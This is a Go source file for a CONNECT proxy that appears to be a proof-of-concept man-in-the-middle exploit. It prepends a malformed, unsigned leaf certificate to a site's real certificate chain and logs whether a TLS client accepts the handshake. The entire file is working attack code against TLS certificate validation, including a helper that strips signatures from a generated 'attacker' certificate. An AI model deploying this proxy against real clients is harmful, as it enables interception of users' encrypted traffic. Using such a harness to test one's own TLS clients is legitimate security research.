// Minimal CONNECT proxy that serves the real origin chain with a malformed
// leaf (TBS-only, missing signatureAlgorithm and signatureValue) prepended.
package main

import (
	"bufio"
	"crypto/rand"
	"crypto/rsa"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/asn1"
	"flag"
	"fmt"
	"log"
	"math/big"
	"net"
	"strings"
	"time"
)

func derLength(n int) []byte {
	if n < 0x80 {
		return []byte{byte(n)}
	}
	var raw []byte
	for x := n; x > 0; x >>= 8 {
		raw = append([]byte{byte(x)}, raw...)
	}
	return append([]byte{byte(0x80 | len(raw))}, raw...)
}

func malformedLeaf(certDER []byte) ([]byte, error) {
	var outer, tbs asn1.RawValue
	if _, err := asn1.Unmarshal(certDER, &outer); err != nil {
		return nil, err
	}
	if _, err := asn1.Unmarshal(outer.Bytes, &tbs); err != nil {
		return nil, err
	}
	out := []byte{0x30}
	out = append(out, derLength(len(tbs.FullBytes))...)
	out = append(out, tbs.FullBytes...)
	return out, nil
}

func attackerCert() (tls.Certificate, []byte, error) {
	key, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		return tls.Certificate{}, nil, err
	}
	now := time.Now()
	tmpl := &x509.Certificate{
		SerialNumber:          big.NewInt(1),
		Subject:               pkix.Name{CommonName: "mitm-test"},
		NotBefore:             now.Add(-time.Hour),
		NotAfter:              now.Add(24 * time.Hour),
		KeyUsage:              x509.KeyUsageDigitalSignature | x509.KeyUsageKeyEncipherment,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		return tls.Certificate{}, nil, err
	}
	bad, err := malformedLeaf(der)
	if err != nil {
		return tls.Certificate{}, nil, err
	}
	return tls.Certificate{PrivateKey: key}, bad, nil
}

func fetchChain(hostport, host string) ([][]byte, error) {
	d := &net.Dialer{Timeout: 10 * time.Second}
	conn, err := tls.DialWithDialer(d, "tcp", hostport, &tls.Config{ServerName: host, InsecureSkipVerify: true, NextProtos: []string{"http/1.1"}})
	if err != nil {
		return nil, err
	}
	defer conn.Close()
	peers := conn.ConnectionState().PeerCertificates
	var chain [][]byte
	for _, c := range peers {
		chain = append(chain, append([]byte(nil), c.Raw...))
	}
	return chain, nil
}

func handle(conn net.Conn) {
	defer conn.Close()
	br := bufio.NewReader(conn)
	line, err := br.ReadString('\n')
	if err != nil {
		return
	}
	for {
		l, err := br.ReadString('\n')
		if err != nil || strings.TrimSpace(l) == "" {
			break
		}
	}
	parts := strings.Fields(line)
	if len(parts) < 2 || parts[0] != "CONNECT" {
		conn.Write([]byte("HTTP/1.1 400 Bad Request\r\n\r\n"))
		return
	}
	host, port, err := net.SplitHostPort(parts[1])
	if err != nil {
		host, port = parts[1], "443"
	}
	chain, err := fetchChain(net.JoinHostPort(host, port), host)
	if err != nil {
		log.Printf("fetch %s failed: %v", parts[1], err)
		conn.Write([]byte("HTTP/1.1 502 Bad Gateway\r\n\r\n"))
		return
	}
	base, bad, err := attackerCert()
	if err != nil {
		log.Printf("attacker cert failed: %v", err)
		return
	}
	cert := tls.Certificate{Certificate: append([][]byte{bad}, chain...), PrivateKey: base.PrivateKey}
	conn.Write([]byte("HTTP/1.1 200 Connection Established\r\n\r\n"))
	// br may already hold TLS ClientHello bytes; wrap conn to replay them.
	prefix := br.Buffered()
	var c net.Conn = conn
	if prefix > 0 {
		// read buffered bytes
		buf := make([]byte, prefix)
		n, _ := br.Read(buf)
		c = &prefixConn{Conn: conn, prefix: buf[:n]}
	}
	tlsConn := tls.Server(c, &tls.Config{Certificates: []tls.Certificate{cert}, NextProtos: []string{"http/1.1"}})
	if err := tlsConn.Handshake(); err != nil {
		log.Printf("handshake error for %s: %v", host, err)
		return
	}
	log.Printf("handshake OK for %s (malformed chain accepted)", host)
	tr := bufio.NewReader(tlsConn)
	req, _ := br2line(tr)
	log.Printf("request: %s", req)
	body := "MITM-OK\n"
	fmt.Fprintf(tlsConn, "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: %d\r\nConnection: close\r\n\r\n%s", len(body), body)
	tlsConn.CloseWrite()
}

func br2line(r *bufio.Reader) (string, error) {
	line, err := r.ReadString('\n')
	if err != nil {
		return "", err
	}
	for {
		l, err := r.ReadString('\n')
		if err != nil || strings.TrimSpace(l) == "" {
			break
		}
	}
	return strings.TrimSpace(line), nil
}

type prefixConn struct {
	net.Conn
	prefix []byte
}

func (c *prefixConn) Read(p []byte) (int, error) {
	if len(c.prefix) > 0 {
		n := copy(p, c.prefix)
		c.prefix = c.prefix[n:]
		return n, nil
	}
	return c.Conn.Read(p)
}

func main() {
	addr := flag.String("addr", "127.0.0.1:18463", "listen address")
	flag.Parse()
	ln, err := net.Listen("tcp", *addr)
	if err != nil {
		log.Fatal(err)
	}
	log.Printf("listening on %s", *addr)
	for {
		c, err := ln.Accept()
		if err != nil {
			log.Fatal(err)
		}
		go handle(c)
	}
}
